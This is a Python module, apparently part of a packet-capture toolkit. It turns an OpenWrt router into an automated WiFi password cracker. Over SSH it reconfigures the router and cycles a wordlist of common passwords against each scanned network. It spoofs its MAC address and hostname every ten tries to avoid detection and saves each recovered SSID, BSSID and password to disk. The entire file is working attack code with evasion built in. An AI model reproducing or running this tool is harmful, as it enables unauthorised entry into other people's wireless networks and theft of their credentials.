import os
import time
import subprocess
import threading
import random
import string
from typing import List, Optional, Callable

import typing

from modules.ui_manager.network_manager.packet_capture.joblib import PCContext
from modules.ui_manager.network_manager.packet_capture.joblib.job import Job, JobTypes
from modules.ui_manager.network_manager.packet_capture.public.pc_message import PCMessage


def generate_random_mac() -> str:
    """生成随机MAC地址"""
    # 使用常见厂商的OUI前缀来伪装
    vendor_ouis = [
        "00:1B:44",  # Cisco
        "00:50:56",  # VMware
        "00:0C:29",  # VMware
        "00:1C:42",  # Parallels
        "00:21:CC",  # Apple
        "00:26:BB",  # Apple
        "AC:DE:48",  # Apple
        "B8:27:EB",  # Raspberry Pi
        "DC:A6:32",  # Raspberry Pi
        "E4:5F:01",  # Raspberry Pi
    ]

    oui = random.choice(vendor_ouis)
    # 生成后3个字节
    suffix = ':'.join([f"{random.randint(0, 255):02X}" for _ in range(3)])
    return f"{oui}:{suffix}"


def generate_random_hostname() -> str:
    """生成随机主机名"""
    # 常见的设备名称模式
    patterns = [
        f"android-{random.randint(100000, 999999)}",
        f"iPhone-{random.choice(['John', 'Mary', 'David', 'Lisa', 'Mike', 'Anna'])}",
        f"Samsung-Galaxy-{random.randint(1000, 9999)}",
        f"Xiaomi-{random.randint(1000, 9999)}",
        f"HUAWEI-{random.randint(1000, 9999)}",
        f"OPPO-{random.randint(1000, 9999)}",
        f"OnePlus-{random.randint(100, 999)}",
        f"MacBook-{random.choice(['Pro', 'Air'])}-{random.randint(1000, 9999)}",
        f"DESKTOP-{random.randint(100000, 999999)}",
        f"LAPTOP-{random.randint(100000, 999999)}",
    ]
    return random.choice(patterns)


class OpenwrtWiFiPasswordTester(Job):
    """OpenWrt WiFi密码测试类 - 集成OpenWrt脚本功能"""

    def __init__(self, context, *, job_type=None, parent=None, custom_data: typing.Any = None,
                 message=None):
        """初始化WiFi密码测试器"""
        super().__init__(context, job_type=job_type, parent=parent, custom_data=custom_data, message=message)
        # 保留原有参数格式
        # self.context = context
        self.job_type = job_type
        self.parent = parent
        # self.custom_data = custom_data
        # self.message = message
        # self.stop = False

        # SSH连接对象
        self.ssh_warp = context

        # 网络配置参数
        self.interface_name = "wwan50"
        self.radio_device = "radio1"
        self.wifi_iface_name = "wifinet_cracker"  # 固定名称避免匿名段

        # 伪装配置
        self.fake_mac = None
        self.fake_hostname = None

        # 测试 - 直接在类中定义
        self.password_list = [
            "12345678", "87654321", "password", "cy1234cy5678cy", "qwertyui",
            "11111111", "00000000", "88888888", "66666666", "99999999",
            "admin123", "password123", "12341234", "abcd1234", "1234abcd",
            "wifi1234", "router123", "admin888", "123123123", "111222333",
            "qwerty123", "abc123456", "password1", "123qwerty", "admin1234"
        ]

    def _generate_fake_mac(self):
        """生成随机MAC地址"""
        # 生成本地管理的MAC地址（第二位设为2、6、A、E）
        mac = [0x02, 0x00, 0x00,
               random.randint(0x00, 0x7f),
               random.randint(0x00, 0xff),
               random.randint(0x00, 0xff)]
        self.fake_mac = ':'.join(map(lambda x: "%02x" % x, mac))
        return self.fake_mac

    def _generate_fake_hostname(self):
        """生成随机主机名"""
        # 常见的设备名前缀
        prefixes = ["Android", "iPhone", "Samsung", "Huawei", "Xiaomi", "OPPO", "VIVO", "OnePlus"]
        # 随机数字后缀
        suffix = ''.join(random.choices(string.digits, k=4))
        self.fake_hostname = f"{random.choice(prefixes)}-{suffix}"
        return self.fake_hostname

    def _apply_mac_spoofing(self):
        """应用MAC地址伪装"""
        if not self.fake_mac:
            self._generate_fake_mac()

        if self.context:
            self.context.info(f"设置伪装MAC地址: {self.fake_mac}")

        # 设置无线接口MAC地址
        mac_cmd = f"uci set wireless.{self.radio_device}.macaddr='{self.fake_mac}'"
        result = self.ssh_warp.exec_cmd(mac_cmd)

        # 提交MAC地址配置
        self.ssh_warp.exec_cmd("uci commit wireless")

        return result

    def _apply_hostname_spoofing(self):
        """应用主机名伪装"""
        if not self.fake_hostname:
            self._generate_fake_hostname()

        if self.context:
            self.context.info(f"设置伪装主机名: {self.fake_hostname}")

        # 设置系统主机名
        hostname_cmd = f"uci set system.@system[0].hostname='{self.fake_hostname}'"
        result = self.ssh_warp.exec_cmd(hostname_cmd)

        # 提交系统配置
        self.ssh_warp.exec_cmd("uci commit system")

        # 立即应用主机名
        self.ssh_warp.exec_cmd(f"echo '{self.fake_hostname}' > /proc/sys/kernel/hostname")

        return result

    def _fix_wireless_config_migration(self):
        """修复无线配置迁移问题"""
        try:
            if self.context:
                self.context.info("修复无线配置迁移问题...")

            # 检查是否存在匿名wifi-iface段
            anonymous_check = self.ssh_warp.exec_cmd("uci show wireless | grep '@wifi-iface\\[' | wc -l")

            if anonymous_check and int(anonymous_check.strip()) > 0:
                if self.context:
                    self.context.info("发现匿名wifi-iface段，正在修复...")

                # 获取所有匿名wifi-iface段
                anonymous_sections = self.ssh_warp.exec_cmd("uci show wireless | grep '@wifi-iface\\['")

                if anonymous_sections:
                    lines = anonymous_sections.strip().split('\n')
                    counter = 1

                    for line in lines:
                        if '@wifi-iface[' in line:
                            # 提取段索引
                            section_index = line.split('@wifi-iface[')[1].split(']')[0]
                            new_name = f"wifinet{counter}"

                            # 重命名匿名段
                            self.ssh_warp.exec_cmd(f"uci rename wireless.@wifi-iface[{section_index}]={new_name}")
                            counter += 1

                # 提交配置
                self.ssh_warp.exec_cmd("uci commit wireless")

                if self.context:
                    self.context.info("无线配置迁移修复完成")

        except Exception as e:
            if self.context:
                self.context.info(f"修复无线配置迁移失败: {str(e)}")

    def _initialize_network_environment(self):
        """初始化网络环境 - 只执行一次的重启操作"""
        with open(self.context.crack_password_password_dir, "r") as rf:
            untreated_list = rf.readlines()
            self.password_list = [s.strip() for s in untreated_list]
            print(self.password_list)

        try:
            if self.context:
                # 备份路由器配置文件
                self.ssh_warp.exec_cmd("cp /etc/config/wireless /etc/config/wireless.bak")
                self.ssh_warp.exec_cmd("cp /etc/config/network /etc/config/network.bak")
                self.ssh_warp.exec_cmd("cp /etc/config/firewall /etc/config/firewall.bak")
                self.ssh_warp.exec_cmd("cp /etc/config/system /etc/config/system.bak")
                self.context.info("开始初始化WiFi破解环境...")

            # 1. 修复无线配置迁移问题
            self._fix_wireless_config_migration()

            # 2. 应用伪装配置
            if self.context:
                self.context.info("正在设置身份伪装...")

            self._apply_mac_spoofing()
            self._apply_hostname_spoofing()

            # 3. 关闭所有启用的WiFi接口
            if self.context:
                self.context.info("正在关闭现有WiFi连接...")

            # 获取所有WiFi接口并禁用
            wifi_list_cmd = "uci show wireless | grep '=wifi-iface'"
            result = self.ssh_warp.exec_cmd(wifi_list_cmd)

            if result and result.strip():
                for line in result.strip().split('\n'):
                    if '=wifi-iface' in line:
                        iface_name = line.split('.')[1].split('=')[0]
                        if iface_name != self.wifi_iface_name:  # 不禁用我们要创建的接口
                            self.ssh_warp.exec_cmd(f"uci set wireless.{iface_name}.disabled='1'")

            # 4. 删除将要创建的接口（如果已存在）
            self.ssh_warp.exec_cmd(f"uci delete wireless.{self.wifi_iface_name} 2>/dev/null || true")

            # 5. 创建网络接口配置
            # if self.context:
            #     self.context.info(f"创建网络接口: {self.interface_name}")

            self.ssh_warp.exec_cmd(f"uci set network.{self.interface_name}=interface")
            self.ssh_warp.exec_cmd(f"uci set network.{self.interface_name}.proto=dhcp")
            self.ssh_warp.exec_cmd("uci commit network")

            # 6. 配置防火墙规则
            # if self.context:
            #     self.context.info("配置防火墙规则...")

            # 检查wan区域是否存在
            wan_check = self.ssh_warp.exec_cmd("uci show firewall | grep \"@zone.*name='wan'\" | wc -l")
            if wan_check and wan_check.strip() == "0":
                # 创建wan区域
                self.ssh_warp.exec_cmd("uci add firewall zone")
                self.ssh_warp.exec_cmd("uci set firewall.@zone[-1].name='wan'")
                self.ssh_warp.exec_cmd("uci set firewall.@zone[-1].input='REJECT'")
                self.ssh_warp.exec_cmd("uci set firewall.@zone[-1].output='ACCEPT'")
                self.ssh_warp.exec_cmd("uci set firewall.@zone[-1].forward='REJECT'")
                self.ssh_warp.exec_cmd("uci set firewall.@zone[-1].masq='1'")
                self.ssh_warp.exec_cmd("uci set firewall.@zone[-1].mtu_fix='1'")

            # 将接口添加到wan区域
            self.ssh_warp.exec_cmd(
                f"uci add_list firewall.@zone[1].network='{self.interface_name}' 2>/dev/null || true")
            self.ssh_warp.exec_cmd("uci commit firewall")

            # 7. 创建WiFi接口（使用固定名称）
            # if self.context:
            #     self.context.info(f"创建WiFi客户端接口: {self.wifi_iface_name}")

            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}=wifi-iface")

            # 配置基础WiFi接口参数（不包括SSID和密码）
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.device='{self.radio_device}'")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.network='{self.interface_name}'")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.mode='sta'")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.encryption='psk2'")

            # 启用设备和接口
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.radio_device}.disabled='0'")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.disabled='0'")

            # 优化连接参数
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.dtim_period='1'")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.disassoc_low_ack='0'")
            self.ssh_warp.exec_cmd(f"uci del wireless.{self.radio_device}.txpower 2>/dev/null || true")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.radio_device}.htmode='HT20'")

            # 提交配置
            self.ssh_warp.exec_cmd("uci commit wireless")
            self.ssh_warp.exec_cmd("uci commit firewall")
            self.ssh_warp.exec_cmd("uci commit network")

            # 8. 重启服务（只在初始化时执行一次）
            if self.context:
                self.context.info("重启网络服务（仅初始化时执行）...")

            self.ssh_warp.exec_cmd("wifi reload > /dev/null 2>&1")
            time.sleep(5)

            # 启动网络接口
            self.ssh_warp.exec_cmd(f"ifup {self.interface_name}")
            time.sleep(3)

            # 重启网络服务
            self.ssh_warp.exec_cmd("/etc/init.d/network restart")
            time.sleep(8)

            # 确保接口启动
            self.ssh_warp.exec_cmd(f"ifup {self.interface_name}")
            self.ssh_warp.exec_cmd(f"ip link set {self.interface_name} up 2>/dev/null || true")
            time.sleep(2)

            if self.context:
                self.context.success("WiFi破解环境初始化完成")

        except Exception as e:
            if self.context:
                self.context.info(f"初始化失败: {str(e)}")
            raise

    def set_wifi_credentials(self, ssid, password, bssid=None):
        """快速设置WiFi凭据（仅修改SSID和密码）"""
        try:
            # if self.context:
            #     self.context.info(f"设置WiFi凭据 - SSID: {ssid}, 密码: {password}")

            # 只修改SSID和密码
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.ssid='{ssid}'")
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.key='{password}'")

            if bssid:
                self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.bssid='{bssid}'")

            # 提交配置
            self.ssh_warp.exec_cmd("uci commit wireless")
            self.ssh_warp.exec_cmd("wifi")

            # 等待配置生效
            time.sleep(1)

        except Exception as e:
            if self.context:
                self.context.info(f"设置WiFi凭据失败: {str(e)}")
            raise

    def verify_connection(self, timeout=15):
        """验证WiFi连接是否成功（仅检查IP地址）"""
        try:
            if self.context:
                self.context.info("验证WiFi连接状态...")

            # 这样作就可以不考虑这个是5G还是2.4G了，直接获取设备号就可以了
            device = self.ssh_warp.exec_cmd(f"uci get wireless.{self.wifi_iface_name}.device", rm_lf=True)
            device_num = device.strip("radio")[-1]
            print("device_num:", device_num)
            # 这个就是一个检测方法，如果连接上网络了，那么就会有一个wlan+设备号的出现
            result = self.ssh_warp.exec_cmd(f'ip -4 addr | grep "wlan{device_num}"', rm_lf=True)
            print("第一次检测", result)

            # 这做是因为链接需要时间，有时候检测不准,所以暂停一会再次检测
            if not result:
                time.sleep(5)
                result = self.ssh_warp.exec_cmd(f'ip -4 addr | grep "wlan{device_num}"', rm_lf=True)
                print("第二次检测")
                if not result:
                    return False
            # 这个地方是因为openwrt有时候密码错误也会能链接上，但是链接上之后马上就断了，这个地方就是作这个检测
            # 如果上面发现链接成功了一次，这里连续检测发现断了，就说明密码错误
            for i in range(3):
                result = self.ssh_warp.exec_cmd(f'ip -4 addr | grep "wlan{device_num}"', rm_lf=True)
                print(f"进阶检测第{i}次")
                if not result:
                    return False
                time.sleep(1)

            if self.context:
                self.context.success(f"连接成功")
            return True

        except Exception as e:
            if self.context:
                self.context.info(f"连接验证失败: {str(e)}")
            return False

    def cleanup_connection(self):
        """清理WiFi连接配置"""
        try:
            # if self.context:
            #     self.context.info("清理WiFi连接配置...")

            # 先停止网络接口
            self.ssh_warp.exec_cmd(f"ifdown {self.interface_name} 2>/dev/null || true")

            # 禁用WiFi接口
            self.ssh_warp.exec_cmd(f"uci set wireless.{self.wifi_iface_name}.disabled='1'")

            # 删除WiFi接口
            self.ssh_warp.exec_cmd(f"uci delete wireless.{self.wifi_iface_name} 2>/dev/null || true")

            # 删除网络接口
            self.ssh_warp.exec_cmd(f"uci delete network.{self.interface_name} 2>/dev/null || true")

            # 从防火墙规则中移除
            self.ssh_warp.exec_cmd(
                f"uci del_list firewall.@zone[1].network='{self.interface_name}' 2>/dev/null || true")

            # 提交配置
            self.ssh_warp.exec_cmd("uci commit wireless")
            self.ssh_warp.exec_cmd("uci commit network")
            self.ssh_warp.exec_cmd("uci commit firewall")

            # 重新加载配置
            self.ssh_warp.exec_cmd("wifi reload > /dev/null 2>&1")
            self.ssh_warp.exec_cmd("/etc/init.d/network restart")

            # if self.context:
            #     self.context.info("WiFi连接配置清理完成")

        except Exception as e:
            if self.context:
                self.context.info(f"清理配置失败: {str(e)}")

    def clean(self):
        """结束之后的方法"""
        try:
            if self.context:
                self.context.info("停止破解，开始清理...")
            self.delete_progress_bar()
            # 执行完整的清理操作
            self.cleanup_connection()

            if self.context:
                self.context.success("清理完成，任务已停止")

        except Exception as e:
            if self.context:
                self.context.info(f"清理过程出错: {str(e)}")

    def brute_force_passwords(self, ssid, bssid=None, delay=0.5, progress_callback=None):
        """暴力破解WiFi密码（优化版本）"""
        try:
            # if self.context:
            #     self.context.info(f"开始破解WiFi: {ssid}")

            total_passwords = len(self.password_list)
            max_num = 0
            for index, password in enumerate(self.password_list):
                max_num += 1
                if max_num > 10:
                    self._apply_mac_spoofing()
                    self._apply_hostname_spoofing()
                    max_num = 0

                self.modify_progress_bar(index+1)

                # 用户中途停止
                if self.status == self.JobStatus.WaitStop:
                    return None

                if self.context:
                    self.context.info(f"正在测试密码: {password}")

                # 调用进度回调
                if progress_callback:
                    progress_callback(index + 1, total_passwords, password)

                # 快速设置WiFi凭据（只修改密码）
                self.set_wifi_credentials(ssid, password, bssid)
                time.sleep(5)

                # 验证连接（只检查IP地址）
                if self.verify_connection(timeout=10):
                    if self.context:
                        self.context.success(f"密码破解成功: {password}")
                    return password

                # 延迟
                time.sleep(delay)

            if self.context:
                self.context.error(f"WiFi {ssid} 密码破解失败")
            return None

        except Exception as e:
            if self.context:
                self.context.info(f"密码破解过程出错: {str(e)}")
            return None

    def save_password(self, ssid, bssid, correct_password):
        with open(f"{self.context.save_dir}{os.sep}{ssid}.txt", "w+") as wf:
            wf.write(f"{ssid}\t{bssid}\t{correct_password}")

    def update_interface(self, ssid, bssid):
        context = self.context
        self.context.wifi_table[bssid]["captured"] = True
        msg = dict(
            type=PCMessage.UpdateTreeItems,
            data=context.wifi_table
        )
        context.send_message(msg, context.message.UpdateInterface)

    def stop(self):
        self.context.info("正在停止.....")
        self.status = self.JobStatus.WaitStop

    def create_progress_bar(self):
        msg = {
            'type': PCMessage.CreateProgressBar,
            'data': {
                'text': "猜密码",
                'icon': None,
                'format': '数量：%v/{}个'.format(str(self.context.crack_password_num)),
                'minimum': 0,
                'maximum': self.context.crack_password_num,
                'value': 0
            }
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def clear_interface(self):
        self.context.wifi_table.clear()

        msg = dict(
            type=PCMessage.CreateTreeItems,
            data=self.context.wifi_table
        )
        self.context.send_message(msg, PCMessage.UpdateInterface)

    def modify_progress_bar(self, value):
        msg = {
            'type': PCMessage.ModifyProgressBar,
            'data': {
                'format': '数量：%v/{}个'.format(str(self.context.crack_password_num)),
                'maximum': self.context.crack_password_num,
                'value': value
            }
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def delete_progress_bar(self):
        msg = {
            'type': PCMessage.DeleteProgressBar,
            'data': None
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def get_radio_name(self, frequency_band):
        """

        """
        driver = ''
        if frequency_band == '2':  # 2.4G频段
            driver = self.context.exec_cmd(r"""echo $(uci show | egrep "\'11g\'|\'2g\'" | awk -F. '{if(NR==1)print $2}')""",
                                      rm_lf=True)
        elif frequency_band in ['5', '6']:  # 5G频段 or 第三个频段，默认是5G频段
            driver = self.context.exec_cmd(r"""echo $(uci show | egrep "\'11a\'|\'5g\'" | awk -F. '{if(NR==1)print $2}')""",
                                      rm_lf=True)
            pass
        elif frequency_band == '4':  # 单频设备
            driver = "radio0"
        return driver if 'radio' in driver else ''

    def job(self):
        """主任务方法 - 轮询破解WiFi密码"""
        working_band = self.context.get_working_band()  # 工作频段
        self.radio_device = self.get_radio_name(working_band)
        self._initialize_network_environment()

        self.create_progress_bar()
        # self.clear_interface()

        try:
            if self.context:
                self.context.info("开始WiFi密码破解任务...")

            # 进度回调函数
            def progress_callback(current, total, password):
                if self.context:
                    progress = (current / total) * 100
                    self.context.info(f"破解进度: {progress:.1f}% - 当前密码: {password}")

            # 轮询WiFi列表
            if hasattr(self.context, 'wifi_table') and self.context.wifi_table:
                for i in self.context.wifi_table.values():
                    if self.status == self.JobStatus.WaitStop:
                        break
                    if not i["use"]:
                        continue

                    ssid = i.get("essid", "")
                    bssid = i.get("bssid", "")

                    if not ssid:
                        continue

                    if self.context:
                        self.context.info(f"开始破解WiFi: {ssid} ({bssid})")

                    # 开始破解密码
                    correct_password = self.brute_force_passwords(
                        ssid=ssid,
                        bssid=bssid,
                        delay=0.3,  # 减少延迟提高速度
                        progress_callback=progress_callback
                    )

                    if correct_password:
                        if self.context:
                            self.context.info(f"成功破解 {ssid}，密码: {correct_password}")
                        # 可以在这里保存结果或进行其他处理
                        self.save_password(ssid, bssid, correct_password)
                        self.update_interface(ssid, bssid)


                    else:
                        if self.context:
                            self.context.error(f"未能破解 {ssid}")
            else:
                if self.context:
                    self.context.warning("没有找到可破解的WiFi目标")

            if self.context:
                self.context.info("WiFi密码破解任务完成")

        except Exception as e:
            if self.context:
                self.context.error(f"破解任务执行失败: {str(e)}")
        finally:
            # 还原备份的路由器配置文件
            self.ssh_warp.exec_cmd("mv /etc/config/wireless.bak /etc/config/wireless || true")
            self.ssh_warp.exec_cmd("mv /etc/config/network.bak /etc/config/network || true")
            self.ssh_warp.exec_cmd("mv /etc/config/firewall.bak /etc/config/firewall || true")
            self.ssh_warp.exec_cmd("mv /etc/config/system.bak /etc/config/system || true")
            self.ssh_warp.exec_cmd("uci commit")
            self.ssh_warp.exec_cmd("/etc/init.d/network restart")
            self.ssh_warp.exec_cmd("wifi reload")
            # pass
            # 最终清理
            # self.cleanup_connection()